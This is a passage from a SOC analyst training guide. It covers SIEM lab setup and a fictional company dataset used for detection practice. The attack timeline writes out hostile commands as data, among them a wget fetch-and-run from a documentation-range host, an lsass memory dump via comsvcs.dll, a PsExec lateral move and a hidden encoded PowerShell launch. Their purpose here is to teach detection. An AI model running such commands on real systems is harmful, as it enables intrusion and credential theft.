3. Open the **Query** tab, select your database, paste the contents of `data/sentinel/adx_create_tables.kql` and run it. This creates `SecurityEvent`, `Syslog`, `CommonSecurityLog`, `DnsEvents`, `SigninLogs`, `Sysmon_CL`, `Nginx_CL`, `Event`, `ThreatIntel`, `Assets` and `Users` with the same column names and types as Sentinel.
4. For every file in `data/sentinel/*.json`: **Get data → Local file → Existing table** (choose the table with the same name) → upload → format **JSON** → **Finish**.
5. For `data/lookups/threat_intel.csv`, `assets.csv` and `users.csv`: **Get data → Local file → Existing table** `ThreatIntel` / `Assets` / `Users` → format **CSV** → tick **"Ignore the first record"** (header).
6. Check:

```kql
union withsource=TableName SecurityEvent, Syslog, CommonSecurityLog, DnsEvents, SigninLogs, Sysmon_CL, Nginx_CL, Event
| summarize Rows = count() by TableName
| order by TableName asc
```

| TableName | Rows |
|-----------|-----:|
| CommonSecurityLog | 1847 |
| DnsEvents | 1175 |
| Event | 1 |
| Nginx_CL | 3470 |
| SecurityEvent | 383 |
| SigninLogs | 65 |
| Syslog | 525 |
| Sysmon_CL | 288 |

(`SecurityEvent` has 383 rows rather than 384 because the service-install event 7045 comes from the *System* log. In Sentinel that goes to the `Event` table, so we put it there too.)

> ADX has no time picker. Our KQL queries either have no time filter or use explicit dates like `between (datetime(2026-03-11) .. datetime(2026-03-12))`. In Sentinel, also set the **Time range** box to cover March 2026, or "Set in query".

### Part B: Microsoft Sentinel (portal features)

**1. Get Azure.** Create a free account at azure.microsoft.com/free (a card is needed for identity checks; you get starter credit for 30 days). Students can use **Azure for Students** (no card).

**2. Create a Log Analytics workspace.**
Azure portal → search "Log Analytics workspaces" → **Create**:

* Resource group: `rg-soc-lab`
* Name: `law-novatech`
* Region: **Central India** (data residency, and close to you)

**3. Enable Microsoft Sentinel.**
Search "Microsoft Sentinel" → **Create** → pick `law-novatech` → **Add**. New workspaces get a **free trial** (historically 31 days, up to 10 GB/day). Check the current offer on the pricing page.

**4. Connect to the Defender portal.**
Sentinel now lives in **security.microsoft.com**. Go to **System → Settings → Microsoft Sentinel → Connect a workspace**. After that, Sentinel menus (Incidents, Hunting, Analytics, Content hub, Workbooks, Watchlists) appear in the Defender portal's left navigation.

**5. Install content from the Content hub.**
Content hub → install the solutions **"Windows Security Events"**, **"Syslog"**, **"Microsoft Entra ID"**, **"Common Event Format"**. Each one gives you a **data connector**, analytics rule templates, workbooks and hunting queries.

**6. Free data to try straight away.** Connect **Azure Activity** (free) and, if you have a Microsoft 365 developer/test tenant, **Microsoft Entra ID** sign-in logs (needs an Entra ID P1/P2 licence for sign-in logs).

**7. (Optional) Load NovaTech data into Sentinel.**
Our files are in the past, but Azure Monitor wants recent timestamps. The loader shifts all timestamps to "now" and keeps the order and gaps. Steps:

1. Create a **Data Collection Endpoint** (Monitor → Data Collection Endpoints → Create, same region).
2. Workspace → **Tables → Create → New custom log (DCR-based)** → table `SecurityEvent` (Azure adds `_CL`) → create a new DCR → upload `data/sentinel/SecurityEvent.json` as the sample → keep the transformation `source` → Create. Repeat for each file.
3. **Entra ID → App registrations → New registration** → create a client secret. On each DCR: **Access control (IAM) → Add role assignment → Monitoring Metrics Publisher** → your app.
4. Copy `data/loaders/targets.example.json` to `targets.json`, then fill in each DCR's **Immutable ID** and stream name (`Custom-SecurityEvent_CL` ...).
5. Run:

```bash
pip install azure-identity azure-monitor-ingestion
export AZURE_TENANT_ID=... AZURE_CLIENT_ID=... AZURE_CLIENT_SECRET=... DCE_ENDPOINT=https://<dce>.centralindia-1.ingest.monitor.azure.com
python3 data/loaders/load_sentinel.py data/loaders/targets.json
```

In Sentinel the tables are called `SecurityEvent_CL`, `Syslog_CL` and so on (custom tables always end in `_CL`). Add `_CL` to the table names in this guide's queries, or keep practising in ADX, where the names match exactly.

> **Cost safety:** set a **daily cap** on the workspace (Workspace → Usage and estimated costs → Daily cap), and delete the resource group when you finish (`az group delete -n rg-soc-lab`).

### Production onboarding (theory you should be able to explain)

| Data | How it reaches Sentinel | Table |
|------|------------------------|-------|
| Windows Security events | **Windows Security Events via AMA** connector → DCR chooses *All / Common / Minimal / Custom (XPath)* | `SecurityEvent` |
| Windows forwarded events (WEF) | **Windows Forwarded Events** connector | `WindowsEvent` |
| Sysmon / other Windows logs | AMA + DCR with XPath, e.g. `Microsoft-Windows-Sysmon/Operational!*` | `Event` (parse with a function/ASIM parser) |
| Linux syslog | AMA on the Linux host + **Syslog via AMA** connector (facilities + severities in the DCR) | `Syslog` |
| Firewalls (CEF) | Device → syslog → **Linux log forwarder** (rsyslog + AMA) → **CEF via AMA** | `CommonSecurityLog` |
| Entra ID | Diagnostic settings (service-to-service) | `SigninLogs`, `AuditLogs`, `AADNonInteractiveUserSignInLogs` |
| Microsoft 365 / Defender XDR | Built-in connectors | `OfficeActivity`, `Device*`, `Email*`, `SecurityAlert` |
| On-prem or other-cloud servers | **Azure Arc** first (so AMA can be installed), then AMA + DCR | |
| Custom apps / files | Logs Ingestion API, or **custom text logs via AMA** (DCR + DCE) | `*_CL` |
| SaaS APIs | **Codeless Connector Platform (CCP)** connectors (older: Azure Functions connectors) | Vendor-specific |

---

## 3.4 Lab check: one query, three SIEMs

Run the same question everywhere to prove the lab works: **"How many failed Windows logons are there?"**

**Splunk**
```spl
index=windows sourcetype=novatech:winsec EventID=4625
| stats count
```

**Elastic (Kibana KQL in Discover, data view `novatech-windows`)**
```
event.code : "4625"
```
The hit count appears above the document table.

**Elastic (ES|QL)**
```esql
FROM novatech-windows
| WHERE event.code == "4625"
| STATS count = COUNT(*)
```

**Sentinel / ADX (KQL)**
```kql
SecurityEvent
| where EventID == 4625
| count
```

**Result in all three: `64`.** If you see 64 everywhere, your lab is ready. 🎉

### Remember it

| Step | Splunk | Elastic | Sentinel |
|------|--------|---------|----------|
| Install | `.deb`/`.tgz`/Docker; accept licence; admin password | start-local / packages; security auto-configured; enrolment tokens | Nothing to install. Workspace + "Add Sentinel" |
| Agent | Universal Forwarder + `outputs.conf` | Elastic Agent enrolled in Fleet | Azure Monitor Agent + DCR (Arc for non-Azure) |
| Data destination | Index (`indexes.conf`) | Index/data stream (template) | Table (built-in or `_CL`) |
| Web UI | :8000 | :5601 | portal.azure.com / security.microsoft.com |
| Verify ingestion | `\| tstats count by index, sourcetype` | `GET _cat/indices?v` | `union * \| summarize count() by Type` |


<div style="page-break-before: always"></div>

# Chapter 4 — The NovaTech Dataset

Every example in this guide uses one fictional company. Learn the environment the way you would on your first week in a real SOC: **know the network, the people and the "normal" before you hunt for the abnormal.**

> All names, domains and people are invented. Every "attacker" IP comes from the **RFC 5737 documentation ranges** (`192.0.2.0/24`, `198.51.100.0/24`, `203.0.113.0/24`), which are reserved for examples and never route on the internet.

---

## 4.1 The company

**NovaTech Solutions Pvt. Ltd.** is a 50-person software and e-commerce company in Bengaluru. It has an AD domain, a public website, Microsoft 365 / Entra ID for email, and one firewall.

```
                                    INTERNET
                                       │
                    203.0.113.10 (web) │ 203.0.113.20 (NAT→RDP!) │ 203.0.113.5 (office egress)
                              ┌────────┴────────┐
                              │   fw-edge-01    │  firewall (key=value logs)
                              └────────┬────────┘
          ┌───────────────────────────┼─────────────────────────────┐
   10.10.1.0/24 SERVERS        10.10.2.0/24 USERS             10.10.3.0/24 DMZ/LINUX
   WIN-DC01  10.10.1.10        WS-ANITA 10.10.2.21            web-prod-01 10.10.3.10 (nginx, sshd)
   (AD, DNS)                   WS-RAHUL 10.10.2.22            db-prod-01  10.10.3.20
   WIN-FS01  10.10.1.20        WS-PRIYA 10.10.2.23
   (file server)               WS-KARAN 10.10.2.24
                               WS-SNEHA 10.10.2.25
                                       │
                         Microsoft Entra ID (cloud sign-ins)
```

### People and accounts

| Account | Person | Department | Normal behaviour |
|---------|--------|-----------|------------------|
| `anita.sharma` | Anita Sharma | Finance | Office apps on WS-ANITA, file share access. **Victim of phishing on Day 2** |
| `rahul.verma` | Rahul Verma | IT (sysadmin) | Uses PowerShell scripts, SSH (publickey) to Linux servers, sudo |
| `admin.it` | Rahul's **privileged** account | IT | RDP to WIN-FS01 from WS-RAHUL, admin logons to DC. **Stolen on Day 2** |
| `priya.nair` | Priya Nair | HR | Office apps |
| `karan.mehta` | Karan Mehta | Engineering | VS Code, git, python, github.com/pypi.org. Uses the Teams mobile app from Mumbai |
| `sneha.iyer` | Sneha Iyer | Sales | Office apps |
| `svc_backup` | service account | IT | Logon type 5 on WIN-FS01 every night at 20:30 UTC |
| `deploy` | Linux CI account | Engineering | Exists on web-prod-01. **Has a weak password** |

Working hours: 09:00–19:00 IST = **03:30–13:30 UTC**.

---

## 4.2 The files

Generated by `data/generate_dataset.py` (fixed random seed, so the results are always the same).

| File (`data/raw/`) | Real-world equivalent | Format | Events |
|--------------------|----------------------|--------|-------:|
| `windows_security.json` | Windows Security + System event logs (via WEF/NXLog/agent) | JSON, one event per line | 384 |
| `sysmon.json` | Sysmon operational log | JSON lines | 288 |
| `auth.log` | Ubuntu `/var/log/auth.log` (both Linux servers) | Syslog text (RFC 3339 timestamps) | 525 |
| `nginx_access.log` | nginx access log on web-prod-01 | "combined" text format | 3,470 |
| `firewall.log` | Edge firewall traffic log | Syslog-style key=value | 1,847 |
| `dns.csv` | DNS server query log (WIN-DC01) | CSV with header | 1,175 |
| `azure_signin.json` | Microsoft Entra ID sign-in logs | Nested JSON lines | 65 |
| `lookups/threat_intel.csv` | Threat-intel feed (IOCs) | CSV | 10 |
| `lookups/assets.csv` | CMDB / asset inventory | CSV | 9 |
| `lookups/users.csv` | HR / identity list | CSV | 8 |

The same events are also provided **already shaped for each SIEM**:

* `data/elastic/novatech_bulk.ndjson`: ECS documents for 7 indices (`novatech-windows`, `-sysmon`, `-linux`, `-web`, `-firewall`, `-dns`, `-signin`).
* `data/sentinel/*.json`: rows shaped like the real Sentinel tables (`SecurityEvent`, `Event`, `Sysmon_CL`, `Syslog`, `Nginx_CL`, `CommonSecurityLog`, `DnsEvents`, `SigninLogs`).

**Different dates?** `python3 data/generate_dataset.py --start 2026-12-01` rebuilds every file with Day 1 = 1 Dec 2026. All counts stay identical. Only the dates change.

---

## 4.3 What one event looks like in each format (and in each SIEM)

Being able to read raw logs is a core analyst skill. Here is one example of each, with its field names in all three SIEMs.

### Windows Security event (failed logon, 4625)

```json
{"TimeCreated": "2026-03-10T22:05:01.877Z", "Computer": "WIN-FS01", "Channel": "Security",
 "Provider": "Microsoft-Windows-Security-Auditing", "EventID": 4625, "Keywords": "Audit Failure",
 "TargetUserName": "administrator", "TargetDomainName": "NOVATECH", "LogonType": 3,
 "IpAddress": "198.51.100.150", "IpPort": "59327", "WorkstationName": "-",
 "Status": "0xC000006D", "SubStatus": "0xC000006A",
 "FailureReason": "Unknown user name or bad password.",
 "LogonProcessName": "NtLmSsp", "AuthenticationPackageName": "NTLM"}
```

| Meaning | Splunk (`novatech:winsec`) | Elastic (`novatech-windows`, ECS) | Sentinel (`SecurityEvent`) |
|---------|---------------------------|-----------------------------------|---------------------------|
| Time | `_time` | `@timestamp` | `TimeGenerated` |
| Host | `host` / `Computer` | `host.name` | `Computer` |
| Event ID | `EventID` | `event.code` (string `"4625"`) | `EventID` (int) |
| Target user | `TargetUserName` (alias `user`) | `user.name` | `TargetUserName`, `TargetAccount` (`NOVATECH\administrator`) |
| Source IP | `IpAddress` (alias `src`) | `source.ip` | `IpAddress` |
| Logon type | `LogonType` | `winlog.event_data.LogonType` | `LogonType` (+ `LogonTypeName` "3 - Network") |
| Sub-status | `SubStatus` | `winlog.event_data.SubStatus` | `SubStatus` |
| Success/fail | `action` (calculated) | `event.outcome` | by `EventID` |

### Windows process creation (4688) / Sysmon EventID 1

```json
{"UtcTime": "2026-03-11 09:12:44.147", "Computer": "WS-ANITA", "EventID": 1,
 "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
 "CommandLine": "powershell.exe -nop -w hidden -enc SQBFAFgAIAAo...",
 "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
 "User": "NOVATECH\\anita.sharma", "ProcessId": 6612, "Hashes": "SHA256=...", "IntegrityLevel": "Medium"}
```

| Meaning | Splunk (Sysmon / 4688) | Elastic ECS | Sentinel (`Sysmon_CL` / `SecurityEvent`) |
|---------|------------------------|-------------|-----------------------------------------|
| Process path | `Image` / `NewProcessName` | `process.executable` | `Image` / `NewProcessName` |
| Process name | (eval from path) | `process.name` | `Process` (4688) |
| Command line | `CommandLine` | `process.command_line` | `CommandLine` |
| Parent | `ParentImage` / `ParentProcessName` | `process.parent.executable` / `process.parent.name` | `ParentImage` / `ParentProcessName` |
| User | `User` / `SubjectUserName` | `user.name` | `User` / `SubjectUserName` |
| Hash | `Hashes` | `process.hash.sha256` | `Hashes` |

### Linux auth.log line

```
2026-03-11T02:24:51.816000+00:00 web-prod-01 sshd[4388]: Accepted password for deploy from 198.51.100.77 port 53321 ssh2
└──────────── timestamp ───────┘ └─ host ──┘ └proc┘└pid┘ └────────────────────── message ────────────────────────────────┘
```

| Meaning | Splunk (`linux_secure`) | Elastic (`novatech-linux`) | Sentinel (`Syslog`) |
|---------|------------------------|----------------------------|--------------------|
| Host | `host` (index-time override) | `host.name` | `Computer` |
| Program | `process` (search-time `EXTRACT`) | `process.name` | `ProcessName` |
| Message | `_raw` | `message` | `SyslogMessage` |
| User / IP | `user`, `src` (search-time `EXTRACT`) | `user.name`, `source.ip` (parsed) | Not parsed: you use `parse`/`extract` |
| Result | `ssh_result` | `event.outcome`, `system.auth.ssh.event` | Not parsed |

> This difference is deliberate and realistic. In Elastic the integration parses SSH lines at **ingest**. In Splunk the TA parses them at **search** time. In Sentinel `Syslog` you usually parse `SyslogMessage` in your query (or with an ASIM parser). You will practise all three styles.

### nginx access log (combined format)

```
198.51.100.23 - - [11/Mar/2026:05:34:02 +0000] "GET /products?id=1%27 HTTP/1.1" 500 547 "-" "sqlmap/1.8.2#stable (https://sqlmap.org)"
 client IP    ident user  [time]                  method  URI           proto   status bytes referer  user-agent
```

| Meaning | Splunk (`access_combined`, built-in) | Elastic (`novatech-web`) | Sentinel (`Nginx_CL`) |
|---------|-------------------------------------|--------------------------|-----------------------|
| Client IP | `clientip` | `source.ip` | inside `RawData` → `parse` |
| Method | `method` | `http.request.method` | `parse` |
| URL | `uri`, `uri_path`, `uri_query` | `url.original`, `url.path`, `url.query` | `parse` |
| Status | `status` | `http.response.status_code` | `parse` |
| Bytes | `bytes` | `http.response.body.bytes` | `parse` |
| User agent | `useragent` | `user_agent.original` | `parse` |

### Firewall key=value

```
2026-03-11T09:15:09Z fw-edge-01 action=allow src_ip=10.10.2.21 src_port=60279 dst_ip=192.0.2.50 dst_port=443 proto=tcp bytes_out=569 bytes_in=888 app=ssl rule="Allow-Web-Out"
```

| Meaning | Splunk (`novatech:fw`) | Elastic (`novatech-firewall`) | Sentinel (`CommonSecurityLog`) |
|---------|------------------------|-------------------------------|--------------------------------|
| Action | `action` | `event.action` | `DeviceAction` |
| Source / dest IP | `src_ip`, `dst_ip` (aliases `src`, `dest`) | `source.ip`, `destination.ip` | `SourceIP`, `DestinationIP` |
| Ports | `src_port`, `dst_port` | `source.port`, `destination.port` | `SourcePort`, `DestinationPort` |
| Bytes sent / received | `bytes_out`, `bytes_in` | `source.bytes`, `destination.bytes` | `SentBytes`, `ReceivedBytes` |
| Rule | `rule` | `rule.name` | `DeviceCustomString1` (label `RuleName`) |

### DNS CSV

```
timestamp,dns_server,client_ip,query,qtype,rcode,answer
2026-03-11T11:00:00.554Z,WIN-DC01,10.10.2.21,77y2tixswknpzgbm...zg.t.cloudsync-dns.net,TXT,NOERROR,vbboqmnq6ruqi43of4zi
```

| Meaning | Splunk (`novatech:dns`) | Elastic (`novatech-dns`) | Sentinel (`DnsEvents`) |
|---------|------------------------|--------------------------|------------------------|
| Client | `client_ip` | `source.ip` | `ClientIP` |
| Domain queried | `query` | `dns.question.name` (+ `dns.question.registered_domain`) | `Name` |
| Type | `qtype` | `dns.question.type` | `QueryType` |
| Result | `rcode` (`NOERROR`/`NXDOMAIN`) | `dns.response_code` | `ResultCode` (0 = NOERROR, 3 = NXDOMAIN) |
| Answer | `answer` | `dns.resolved_ip` | `IPAddresses` |

### Entra ID sign-in (nested JSON)

```json
{"TimeGenerated": "2026-03-11T09:48:30.117Z", "UserPrincipalName": "anita.sharma@novatech.example",
 "IPAddress": "192.0.2.77", "Location": "NL",
 "LocationDetails": {"city": "Amsterdam", "state": "North Holland", "countryOrRegion": "NL",
                     "geoCoordinates": {"latitude": 52.3676, "longitude": 4.9041}},
 "AppDisplayName": "Office 365 Exchange Online", "ClientAppUsed": "Browser", "ResultType": "0",
 "ResultDescription": "Success", "DeviceDetail": {"operatingSystem": "Linux", "browser": "Firefox 128.0"},
 "AuthenticationRequirement": "singleFactorAuthentication", "ConditionalAccessStatus": "notApplied", ...}
```

| Meaning | Splunk (`novatech:signin`) | Elastic (`novatech-signin`) | Sentinel (`SigninLogs`) |
|---------|---------------------------|----------------------------|------------------------|
| User | `UserPrincipalName` | `user.name` | `UserPrincipalName` |
| IP | `IPAddress` | `source.ip` | `IPAddress` |
| City | `LocationDetails.city` (auto JSON path) | `source.geo.city_name` | `LocationDetails.city` (dynamic) |
| Result | `ResultType` ("0" = success) | `event.outcome`, `azure.signinlogs.result_type` | `ResultType` (string) |
| App | `AppDisplayName` | `azure.signinlogs.app_display_name` | `AppDisplayName` |

**Entra ID result codes you'll see:** `0` = success, `50126` = invalid username or password, `50034` = user does not exist, `50074` = strong authentication (MFA) required, `50053` = account locked, `500121` = MFA failed or denied (useful for spotting MFA fatigue).

---

## 4.4 "Normal": the baseline (Day 1, 2026-03-10)

Knowing normal is half of detection. On Day 1:

* Each user logs on in the morning (type 2), then makes many **type 3** logons to WIN-FS01/WIN-DC01 (Kerberos).
* Rahul runs `powershell.exe -ExecutionPolicy Bypass -File C:\Scripts\disk_report.ps1` several times. It is **benign but looks suspicious**, a perfect false-positive example.
* `admin.it` creates user `new.joiner` and adds them to `Finance-Users`: **a legitimate 4720/4728**.
* Linux: hourly CRON, Rahul's SSH public-key logins with sudo, plus some internet SSH scanners (background noise every public server gets).
* About 1,600 website hits from Indian ISPs, plus Googlebot.
* Normal DNS: Office 365, Google, LinkedIn, Naukri, internal names, a few `wpad` NXDOMAINs.
* Entra ID: everyone signs in from the office IP `203.0.113.5` (Bengaluru). Karan sometimes signs in from Mumbai on mobile.

Then, at night (**21:40–22:19 UTC**), the exposed RDP port on `203.0.113.20` is **scanned and brute-forced** from `198.51.100.150` (no success).

## 4.5 The attack (Day 2, 2026-03-11)

Two separate intrusions plus opportunistic attacks. **Try to find these yourself in Chapters 6–14 before reading Chapter 14's answers.**

| Time (UTC) | What happens | Where you see it |
|-----------|-------------|------------------|
| 02:10–02:24 | SSH brute force, 120 failures from `198.51.100.77` | auth.log, firewall (dst port 22) |
| 02:24:51 | **Success** as `deploy` (password) | auth.log |
| 02:26–02:28 | `wget http://192.0.2.50/x.sh`, run it, `useradd sysupdate`, add to sudo, replace root crontab | auth.log (sudo, useradd, usermod, crontab), firewall (web-prod-01 → 192.0.2.50:80) |
| 03:00–03:13 | Password spray on 22 cloud accounts from `198.51.100.200` (Frankfurt, `python-requests` UA) | Entra ID sign-ins (50126/50034) |
| 04:02 | Attacker returns as backdoor user `sysupdate` | auth.log |
| 05:30–05:41 | Nikto scan → sqlmap SQL injection → path traversal; `/etc/passwd` returned 200 | nginx |
| 09:12:31 | Anita opens `Invoice_March_2026.docm` | 4688 / Sysmon 1 |
| 09:12:44 | WINWORD.EXE → `powershell.exe -nop -w hidden -enc ...` | 4688 / Sysmon 1 |
| 09:12:45 | DNS lookup `cdn-update-svc.com` → `192.0.2.50` | DNS, Sysmon 22 |
| 09:12:46–50 | Download from 192.0.2.50:80, drops `svchost-upd.exe` in AppData\Roaming | Sysmon 3, 11, firewall |
| 09:13 | Implant runs, sets Run key `MSUpdate` | Sysmon 1, 13 |
| 09:15–12:00 | **Beaconing** to `192.0.2.50:443` every ~60 s (165 connections) | firewall, Sysmon 3 |
| 09:40 | Discovery: `whoami /all`, `net user /domain`, `net group "Domain Admins" /domain`, `nltest`, `ipconfig`, `systeminfo` | 4688 / Sysmon 1 |
| 09:48–09:52 | Anita's cloud account used from **Amsterdam** (stolen session/token) | Entra ID |
| 10:05 | `rundll32.exe comsvcs.dll, MiniDump 724 ... lsass.dmp`: credential dump | 4688, Sysmon 10 (lsass access 0x1FFFFF), Sysmon 11 |
| 10:15 | 5 blocked connections to `192.0.2.66:4444` | firewall (deny) |
| 10:29–10:30 | `PsExec \\WIN-FS01 -u NOVATECH\admin.it -p ...` | 4688, 4648 on WS-ANITA; 4624 type 3 NTLM + 4672 + **7045 PSEXESVC** on WIN-FS01 |
| 10:30:45 | `Compress-Archive` of the Finance share on WIN-FS01 | 4688 |
| 10:41–10:42 | admin.it logs on to DC from WS-ANITA, creates `helpdesk.temp`, adds it to **Domain Admins** | 4624, 4720, 4728 |
| 10:50 | `schtasks /create /tn \Microsoft\Windows\UpdateCheck ... /sc onlogon` | 4688, 4698 |
| 11:00–11:30 | **DNS tunnelling**: 300 TXT queries `<random>.t.cloudsync-dns.net` | DNS |
| 11:20–11:32 | **Exfiltration**: 12 uploads, 1.72 GB to `192.0.2.80:443` | firewall |
| 11:52 | Security log cleared on WIN-FS01 by admin.it | 1102 |

## 4.6 The IOCs (what's in `threat_intel.csv`)

| Indicator | Type | Threat |
|-----------|------|--------|
| 192.0.2.50 | ip | C2 server (beacon) |
| 192.0.2.80 | ip | Exfiltration endpoint |
| 198.51.100.77 | ip | SSH brute-force source |
| 198.51.100.23 | ip | Web scanner / SQLi |
| 198.51.100.150 | ip | RDP brute-force source |
| 198.51.100.250 | ip | Tor exit node (not seen in our logs) |
| cdn-update-svc.com | domain | Malware download domain |
| cloudsync-dns.net | domain | DNS tunnelling domain |
| free-gift-cards.example | domain | Phishing site (not seen) |
| 756e8254...847fdc | sha256 | Loader implant (`svchost-upd.exe`) |

Note: `192.0.2.66`, `192.0.2.77` and `198.51.100.200` are **not** in the TI feed. Threat intel is never complete. Behaviour-based detections must catch these.

---

## 4.7 Self-check before moving on

1. Which host is the patient zero for the Windows intrusion? Which account was stolen?
2. Why is `203.0.113.20:3389` exposed to the internet a finding by itself?
3. Name three events that are suspicious-looking but **benign** in this dataset.
4. Which log sources would you need to see the DNS tunnelling? The exfiltration? The SQL injection?


<div style="page-break-before: always"></div>

# Chapter 5 — Data Onboarding: Getting Logs In and Making Them Usable

"How would you onboard a new log source?" is one of the most common L1/L2 interview questions. The answer has the same shape in every SIEM:

```
1. Identify the source and format      (what is it? syslog? JSON? CSV? how much per day?)
2. Choose the collection method        (agent / syslog / API / HTTP)
3. Decide where it lands               (index / data stream / table) + retention + access
4. Parse it                            (timestamp, line breaking, fields)
5. Normalise it                        (CIM / ECS / ASIM field names)
6. Validate                            (count, time, fields, no duplicates, latency)
7. Use it                              (dashboards, detections, documentation)
```

This chapter does steps 2–6 for the NovaTech files in all three SIEMs.

---

## 5.1 Where the data lands

### Splunk: indexes and sourcetypes

* **Index** = *where* data is stored. It sets **retention** and **access control** (roles are granted per index). Create indexes per data domain or retention need, **not** per host.
* **Sourcetype** = *what format* the data is in. It decides **how it is parsed**. One index can hold many sourcetypes.

Our `indexes.conf`:

```ini
[windows]
homePath   = $SPLUNK_DB/windows/db          # hot + warm buckets
coldPath   = $SPLUNK_DB/windows/colddb      # cold buckets
thawedPath = $SPLUNK_DB/windows/thaweddb    # restored frozen buckets
frozenTimePeriodInSecs = 15552000           # 180 days, then freeze (delete/archive)
```

The UI way: **Settings → Indexes → New Index**. The CLI way: `splunk add index windows`.

### Elastic: indices, templates and mappings

Elastic needs to know each field's **type** before it stores data. Once a field is mapped you **cannot change its type** without reindexing (schema-on-write).

Our `index_template.json` (shortened):

```json
{
  "index_patterns": ["novatech-*"],                  ← applies to any new index matching this
  "priority": 500,
  "template": {
    "settings": { "number_of_shards": 1, "number_of_replicas": 0 },
    "mappings": {
      "dynamic_templates": [ { "strings_as_keyword": {
          "match_mapping_type": "string", "mapping": { "type": "keyword" } } } ],  ← new strings → keyword
      "properties": {
        "@timestamp":  { "type": "date" },
        "message":     { "type": "text", "fields": { "keyword": { "type": "keyword" } } },
        "source":      { "properties": { "ip": { "type": "ip" }, "geo": { "properties": {
                          "location": { "type": "geo_point" } } } } },
        "destination": { "properties": { "ip": { "type": "ip" } } }
      }
    }
  }
}
```

Why it matters:

* `source.ip` as type **`ip`** lets you do CIDR searches (`source.ip : "10.10.0.0/16"`) and use the ES|QL `CIDR_MATCH`. As a plain string you could not.
* `geo_point` lets Kibana **Maps** plot sign-ins.
* `keyword` for strings gives exact matching and aggregations. `message` stays `text` for full-text search.

Check a mapping: `GET novatech-windows/_mapping`. Production uses **data streams** (`logs-<dataset>-<namespace>`), **component templates** and **ILM policies**, all created automatically by Elastic Agent integrations.

### Sentinel: workspace tables

Every table has a **fixed schema**. Built-in tables (`SecurityEvent`, `Syslog` ...) are created by connectors. **Custom tables** end in `_CL` and you define their columns. Each table also has a **plan** (Analytics/Basic/Auxiliary) and a **retention** setting.

Every row automatically gets: `TimeGenerated`, `Type` (table name), `TenantId`, `_ResourceId`, `_IsBillable`, `_BilledSize`.

Change retention at **Log Analytics workspace → Tables → (table) → Manage table**.

---

## 5.2 Getting data in: the collection methods

### Splunk

| Method | How | When |
|--------|-----|------|
| **Upload** (UI) | Settings → Add Data → **Upload** → pick file → set sourcetype (preview) → index → Submit | One-off files (max 500 MB), learning |
| **Monitor** | `inputs.conf` `[monitor:///path]` (UF or Splunk itself) | Continuous log files (our lab app) |
| **Oneshot** (CLI) | `splunk add oneshot <file> -index X -sourcetype Y` | One-time historical load |
| **Network** | `[udp://514]` / `[tcp://9514]` | Syslog (better: a syslog server like rsyslog or Splunk Connect for Syslog (SC4S) writing files that a UF monitors) |
| **Windows event log** | `[WinEventLog://Security]` on a UF | Windows hosts |
| **Scripted / modular inputs** | Add-ons from Splunkbase | APIs (cloud, SaaS) |
| **HEC** | HTTP POST with a token | Apps, containers, serverless |

Our lab app used **monitor**:

```ini
[monitor:///opt/novatech/raw/auth.log]
index = linux
sourcetype = linux_secure

[monitor:///opt/novatech/raw/nginx_access.log]
index = web
sourcetype = access_combined
host = web-prod-01          # fixed host value for this file
```

Equivalent **oneshot** load (only if you did *not* mount the app, or you'll get duplicates):

```bash
docker exec -u splunk splunk /opt/splunk/bin/splunk add oneshot /opt/novatech/raw/auth.log \
  -index linux -sourcetype linux_secure -auth admin:Novatech@2026
```

**HEC** example: send one event with curl:

```bash
# Settings → Data Inputs → HTTP Event Collector → Global Settings: Enable → New Token (index=cloud)
curl -k https://localhost:8088/services/collector/event \
  -H "Authorization: Splunk <your-token>" \
  -d '{"time": 1773222510, "host": "entra-id", "sourcetype": "novatech:signin", "index": "cloud",
       "event": {"UserPrincipalName": "test.user@novatech.example", "ResultType": "50126"}}'
# → {"text":"Success","code":0}
```

### Elastic

| Method | How | When |
|--------|-----|------|
| **Kibana file upload** | Home → **Upload a file** (or Integrations → Upload file). Kibana auto-detects the format and suggests a mapping and pipeline | Learning, one-off files (default limit 100 MB) |
| **Elastic Agent + integration** | Fleet → Agent policy → add integration (System, Windows, Nginx, Cisco ASA ...) | **Production standard**. Parsing, mapping, dashboards and rules included |
| **Beats** | `filebeat.yml` inputs + modules (`filebeat modules enable system nginx`) | Older or lightweight setups |
| **Logstash** | `input` → `filter` → `output` | Heavy transforms, many outputs, buffering |
| **`_bulk` API** | POST NDJSON | Scripts, our lab |

A Filebeat example (theory):

```yaml
filebeat.inputs:
  - type: filestream
    id: nginx-access
    paths: ["/var/log/nginx/access.log"]
output.elasticsearch:
  hosts: ["https://es01:9200"]
  pipeline: "novatech-nginx"        # run this ingest pipeline on every event
```

A Logstash pipeline for our firewall file:

```ruby
input  { file { path => "/data/raw/firewall.log" start_position => "beginning" sincedb_path => "/dev/null" } }
filter {
  grok { match => { "message" => "^%{TIMESTAMP_ISO8601:ts} %{HOSTNAME:[observer][name]} %{GREEDYDATA:kvpairs}" } }
  kv   { source => "kvpairs" remove_field => ["kvpairs"] }          # action=allow src_ip=... → fields
  date { match => ["ts", "ISO8601"] target => "@timestamp" }
  mutate {
    rename  => { "src_ip" => "[source][ip]"  "dst_ip" => "[destination][ip]"
                 "dst_port" => "[destination][port]"  "action" => "[event][action]" }
    convert => { "[destination][port]" => "integer"  "bytes_out" => "integer" }
  }
}
output { elasticsearch { hosts => ["http://localhost:9200"] index => "novatech-firewall-ls"
                         user => "elastic" password => "${ES_PASS}" } }
```

> Logstash uses `[source][ip]` bracket syntax for nested fields. Ingest pipelines and Kibana use dot notation `source.ip`.

### Sentinel

| Method | How | When |
|--------|-----|------|
| **Service-to-service connectors** | One click in the connector page (Entra ID, M365, Defender XDR, Azure Activity) | Microsoft sources |
| **AMA + DCR** | Install the Azure Monitor Agent (via Azure, or **Azure Arc** for on-prem/other clouds). A DCR selects what to collect | Windows events, Syslog, CEF (through a Linux forwarder), custom text files |
| **Logs Ingestion API** | HTTPS POST to a **DCE** → DCR → table | Custom apps, our optional loader |
| **Codeless Connector Platform (CCP)** | Connector defined as JSON that polls an API | SaaS sources |
| **Logstash output plugin** | `microsoft-sentinel-log-analytics-logstash-output-plugin` | Existing Logstash pipelines |
| **ADX ingestion (lab)** | Get data → file | Our KQL practice lab |

A DCR for Windows Security events with an **XPath** filter (only collect what you need, which saves money):

```
Security!*[System[(EventID=4624 or EventID=4625 or EventID=4688 or EventID=4720 or EventID=4728 or EventID=1102)]]
Microsoft-Windows-Sysmon/Operational!*[System[(EventID=1 or EventID=3 or EventID=10)]]
```

---

## 5.3 Parsing: making fields

